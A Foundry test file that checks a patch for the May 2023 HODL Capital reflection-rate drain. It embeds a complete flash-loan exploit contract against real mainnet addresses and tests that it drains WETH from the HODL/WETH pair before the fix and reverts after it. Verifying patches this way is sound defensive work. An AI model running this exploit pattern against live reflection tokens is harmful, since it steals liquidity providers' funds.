// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the HODL Capital reflection-rate drain (May 2023).
//
// The fix (patch/fix.diff): deliver() gets the token's existing onlyOwner
// modifier, so a stranger can no longer burn reflection units out of the
// global _rTotal and desync the HODL/WETH pair's balanceOf from its reserve.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/HODLCapital.sol) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-05-HODLCapital_exp -vv

interface IHODLToken {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
    function transferFrom(address from, address to, uint256 value) external returns (bool);
    function approve(address spender, uint256 value) external returns (bool);
    function deliver(uint256 amount) external;
    function reflectionFromToken(uint256 tAmount, bool deductTransferFee) external returns (uint256);
    function tokenFromReflection(uint256 rAmount) external returns (uint256);
    function owner() external view returns (address);
    function totalFees() external view returns (uint256);
    function isExcluded(address account) external view returns (bool);
}

/// The DeFiHackLabs attack from test/HODLCapital_exp.sol (the same code as the
/// Playground's HODLCapitalExploit), moved into its own contract so it can run
/// against both versions.
contract HODLAttacker {
    IAaveFlashloan aavePool = IAaveFlashloan(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
    IUniswapV2Pair hodl_weth = IUniswapV2Pair(0x28E6cAB57d87E6F85ff650Fb0a7be9BE5e1897d4);
    IHODLToken hodl = IHODLToken(0xEdA47E13fD1192E32226753dC2261C4A14908fb7);
    IERC20 weth = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    uint256 amount1000 = 1000 ether;
    address excludedFromFeeAddress = 0xC9D76A540AC88182119E1AAd80136FC61Cf55fBD;
    uint256 rOwned;
    uint256 slot8;
    uint256 rTotal;
    uint256 times;

    function run() external {
        weth.approve(address(aavePool), type(uint256).max);
        aavePool.flashLoanSimple(address(this), address(weth), 140 ether, new bytes(1), 0);
    }

    function getAmountIn(uint256 amountOut, uint256 reserveIn, uint256 reserveOut)
        internal
        pure
        returns (uint256 amountIn)
    {
        require(amountOut > 0, "UniswapV2Library: INSUFFICIENT_OUTPUT_AMOUNT");
        require(reserveIn > 0 && reserveOut > 0, "UniswapV2Library: INSUFFICIENT_LIQUIDITY");
        uint256 numerator = reserveIn * amountOut * 1000;
        uint256 denominator = (reserveOut - amountOut) * 997;
        amountIn = (numerator / denominator) + 1;
    }

    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut)
        internal
        pure
        returns (uint256 amountOut)
    {
        require(amountIn > 0, "UniswapV2Library: INSUFFICIENT_INPUT_AMOUNT");
        require(reserveIn > 0 && reserveOut > 0, "UniswapV2Library: INSUFFICIENT_LIQUIDITY");
        uint256 amountInWithFee = amountIn * 997;
        uint256 numerator = amountInWithFee * reserveOut;
        uint256 denominator = (reserveIn * 1000) + amountInWithFee;
        amountOut = numerator / denominator;
    }

    function executeOperation(address, uint256, uint256, address, bytes calldata) external payable returns (bool) {
        times = 2;
        (uint256 reserve0, uint256 reserve1,) = hodl_weth.getReserves();
        uint256 amountIn = getAmountIn(amount1000 / 100_000 * 10_001, reserve0, reserve1);
        weth.transfer(address(hodl_weth), amountIn);
        hodl_weth.swap(0, amount1000 / 100_000 * 10_001, address(this), new bytes(0));
        hodl.transfer(excludedFromFeeAddress, 1);
        rTotal = hodl.reflectionFromToken(amount1000, false);
        uint256 attackerBalance = hodl.balanceOf(address(this));
        uint256 attackerROwned = hodl.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        func1c44(10, 1031);

        attackerBalance = hodl.balanceOf(address(this));
        attackerROwned = hodl.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        func1c44(10, 1032);

        attackerBalance = hodl.balanceOf(address(this));
        attackerROwned = hodl.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        func1c44(10, 1032);

        attackerBalance = hodl.balanceOf(address(this));
        attackerROwned = hodl.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        func1c44(10, 1033);

        attackerBalance = hodl.balanceOf(address(this));
        attackerROwned = hodl.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        func1c44(10, 1076);

        func1c44(10, 1053);
        func1c44(5, 1024);
        func1eae(10_000);

        rTotal = hodl.reflectionFromToken(amount1000, false);
        func1c44(10, 1098);
        func1c44(10, 1084);
        func1c44(10, 1069);
        func1c44(10, 1052);
        func1c44(10, 1032);
        func1eae(5000);

        rTotal = hodl.reflectionFromToken(amount1000, false);
        func1c44(10, 1052);
        func1c44(10, 1040);
        func1c44(10, 1026);
        func1c44(3, 1010);
        func1eae(200);

        rTotal = hodl.reflectionFromToken(amount1000, false);
        func1c44(2, 1007);

        (reserve0, reserve1,) = hodl_weth.getReserves();
        amountIn = getAmountIn(reserve1 * 9000 / 10_000, reserve0, reserve1);
        weth.transfer(address(hodl_weth), amountIn);
        hodl_weth.swap(0, reserve1 * 9000 / 10_000, excludedFromFeeAddress, new bytes(0));

        for (uint256 i = 0; i < 15; i++) {
            func2574(900);
        }

        hodl.approve(address(this), type(uint256).max);
        hodl.transferFrom(address(this), excludedFromFeeAddress, 1);
        for (uint256 i = 0; i < 15; i++) {
            func2574(900);
        }

        hodl.transferFrom(address(this), excludedFromFeeAddress, 1);
        for (uint256 i = 0; i < 15; i++) {
            func2574(900);
        }

        hodl.transferFrom(address(this), excludedFromFeeAddress, 1);
        for (uint256 i = 0; i < 8; i++) {
            func2574(900);
        }

        func2574(700);
        func2574(80);
        func26cd(900);
        func26cd(100);
        func26cd(42);

        uint256 pairBalance = hodl.balanceOf(address(hodl_weth));
        (reserve0, reserve1,) = hodl_weth.getReserves();
        uint256 amountOut = getAmountOut(pairBalance - reserve1, reserve1, reserve0);
        hodl_weth.swap(amountOut, 0, address(this), new bytes(0));
        return true;
    }

    function func1c44(uint256 v0, uint256 v1) internal {
        slot8 = v1;
        uint256 v3 = hodl.tokenFromReflection(rTotal / 100 * v0);
        hodl_weth.swap(0, v3, address(this), new bytes(1));
        hodl.transfer(excludedFromFeeAddress, 1);
    }

    function func1eae(uint256 v0) internal {
        (uint256 reserve0, uint256 reserve1,) = hodl_weth.getReserves();
        uint256 amountIn = getAmountIn(amount1000 / 100_000 * v0, reserve0, reserve1);
        weth.transfer(address(hodl_weth), amountIn);
        hodl_weth.swap(0, amount1000 / 100_000 * v0, address(this), new bytes(0));
        hodl.transfer(excludedFromFeeAddress, 1);
    }

    function func2574(uint256 v0) internal {
        hodl.deliver(amount1000 * v0 / 1000);
        hodl_weth.skim(excludedFromFeeAddress);
    }

    function func26cd(uint256 v0) internal {
        hodl.deliver(amount1000 * v0 / 1000);
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        if (times > 5) {
            if (times <= 25) {
                uint256 pairBalance = hodl.balanceOf(address(hodl_weth));
                (, uint256 reserve1,) = hodl_weth.getReserves();
                hodl.deliver((reserve1 - pairBalance) * slot8 / 1000);
                times += 1;
            }
        } else {
            uint256 attackerBalance = hodl.balanceOf(address(this));
            uint256 v14 = hodl.reflectionFromToken(attackerBalance, false);
            uint256 v17 = hodl.tokenFromReflection(v14 - rOwned);
            hodl.deliver(v17);
            uint256 pairBalance = hodl.balanceOf(address(hodl_weth));
            (uint256 reserve0, uint256 reserve1,) = hodl_weth.getReserves();
            uint256 amountIn = getAmountIn(reserve1 - pairBalance, reserve0, reserve1);
            weth.transfer(address(hodl_weth), amountIn * slot8 / 1000);
            times += 1;
        }
    }
}

contract HODLCapitalPatchTest is Test {
    IERC20 constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IHODLToken constant HODL = IHODLToken(0xEdA47E13fD1192E32226753dC2261C4A14908fb7);
    IUniswapV2Pair constant PAIR = IUniswapV2Pair(0x28E6cAB57d87E6F85ff650Fb0a7be9BE5e1897d4);
    address constant OWNER = 0xC9D76A540AC88182119E1AAd80136FC61Cf55fBD;

    uint256 constant ATTACK_PROFIT = 2_343_628_122_674_718_035;
    string constant PATCHED_RUNTIME = "patch/runtime/0xeda47e13fd1192e32226753dc2261c4a14908fb7.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_220_892);
        vm.label(address(HODL), "HODL");
        vm.label(address(PAIR), "HODL/WETH pair");
        vm.label(address(WETH), "WETH");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(HODL), code);
    }

    function _getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut)
        internal
        pure
        returns (uint256 amountOut)
    {
        uint256 amountInWithFee = amountIn * 997;
        amountOut = (amountInWithFee * reserveOut) / (reserveIn * 1000 + amountInWithFee);
    }

    /// Buy HODL directly from the pair (token0 = WETH, token1 = HODL).
    function _buyHodl(address to, uint256 wethIn) internal returns (uint256 amountOut, uint256 got) {
        uint256 beforeBal = HODL.balanceOf(to);
        deal(address(WETH), address(this), wethIn);
        (uint112 r0, uint112 r1,) = PAIR.getReserves();
        amountOut = _getAmountOut(wethIn, r0, r1);
        WETH.transfer(address(PAIR), wethIn);
        PAIR.swap(0, amountOut, to, "");
        got = HODL.balanceOf(to) - beforeBal;
    }

    /// Control: the unpatched token lets the attacker drain WETH from the pair.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        uint256 pairHodlBefore = HODL.balanceOf(address(PAIR));
        HODLAttacker attacker = new HODLAttacker();
        attacker.run();
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH after", WETH.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("vulnerable: pair HODL before", pairHodlBefore, 9);
        emit log_named_decimal_uint("vulnerable: pair HODL after", HODL.balanceOf(address(PAIR)), 9);
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        assertEq(profit, ATTACK_PROFIT, "vulnerable profit");
        assertLt(WETH.balanceOf(address(PAIR)), pairWethBefore, "pair lost WETH");
        assertGt(pairWethBefore - WETH.balanceOf(address(PAIR)), 5 ether, "pair lost more than 5 WETH");
    }

    /// The patched token: deliver() reverts for the attacker, the flash loan unwinds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        uint256 pairHodlBefore = HODL.balanceOf(address(PAIR));
        (uint112 r0Before, uint112 r1Before,) = PAIR.getReserves();

        HODLAttacker attacker = new HODLAttacker();
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: pair WETH", WETH.balanceOf(address(PAIR)), 18);
        emit log_named_decimal_uint("patched: pair HODL", HODL.balanceOf(address(PAIR)), 9);
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertEq(WETH.balanceOf(address(PAIR)), pairWethBefore, "pair keeps its WETH");
        assertEq(HODL.balanceOf(address(PAIR)), pairHodlBefore, "pair HODL balance not inflated");
        assertEq(r0After, r0Before, "reserve0 unchanged");
        assertEq(r1After, r1Before, "reserve1 unchanged");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Ordinary use is unchanged: a buy through the pair and a taxed transfer both settle.
    function test_patched_buyAndTransferStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        (uint256 amountOut, uint256 bought) = _buyHodl(alice, 0.05 ether);
        emit log_named_decimal_uint("patched: swap amountOut", amountOut, 9);
        emit log_named_decimal_uint("patched: alice received", bought, 9);
        // Recipient is not fee-excluded. Reflection-space transfer deducts the 10%
        // tax (the 10% team fee is booked onto the contract separately), so alice
        // lands near 90% of amountOut.
        assertGt(bought, amountOut * 89 / 100, "alice receives most of the swap output");
        assertLt(bought, amountOut, "the transfer tax was taken");

        uint256 sendAmt = bought / 2;
        vm.prank(alice);
        HODL.transfer(bob, sendAmt);
        uint256 bobGot = HODL.balanceOf(bob);
        emit log_named_decimal_uint("patched: alice sent", sendAmt, 9);
        emit log_named_decimal_uint("patched: bob received", bobGot, 9);
        assertGt(bobGot, sendAmt * 89 / 100, "bob receives the transfer minus the tax");
        assertLt(bobGot, sendAmt, "bob does not receive the full amount");
    }

    /// deliver() still works for the owner, the role the token already trusts with its
    /// fees and exclusions, and still refuses everyone else. Ownership is not renounced:
    /// owner() is the fee-excluded sink 0xC9D76A…55fBD, and that account is not in
    /// _isExcluded, so the pre-existing "excluded addresses cannot call this" check passes.
    function test_patched_ownerCanStillDeliver() public {
        _applyPatch();
        assertEq(HODL.owner(), OWNER, "owner at the fork block");
        assertFalse(HODL.isExcluded(OWNER), "owner is not reward-excluded");

        (, uint256 bought) = _buyHodl(OWNER, 0.05 ether);
        assertGt(bought, 0, "owner bought HODL");

        uint256 deliverAmt = bought / 2;
        uint256 feesBefore = HODL.totalFees();
        uint256 ownerBefore = HODL.balanceOf(OWNER);
        uint256 pairBefore = HODL.balanceOf(address(PAIR));
        vm.prank(OWNER);
        HODL.deliver(deliverAmt);
        emit log_named_decimal_uint("patched: owner delivered", deliverAmt, 9);
        emit log_named_decimal_uint("patched: owner balance after", HODL.balanceOf(OWNER), 9);
        emit log_named_decimal_uint("patched: pair HODL gained", HODL.balanceOf(address(PAIR)) - pairBefore, 9);
        assertEq(HODL.totalFees(), feesBefore + deliverAmt, "delivered amount booked as fees");
        assertLt(HODL.balanceOf(OWNER), ownerBefore, "owner balance went down");
        assertGt(HODL.balanceOf(address(PAIR)), pairBefore, "holders, incl. the pair, gain reflections");

        address mallory = makeAddr("mallory");
        vm.prank(mallory);
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        HODL.deliver(1);
    }
}
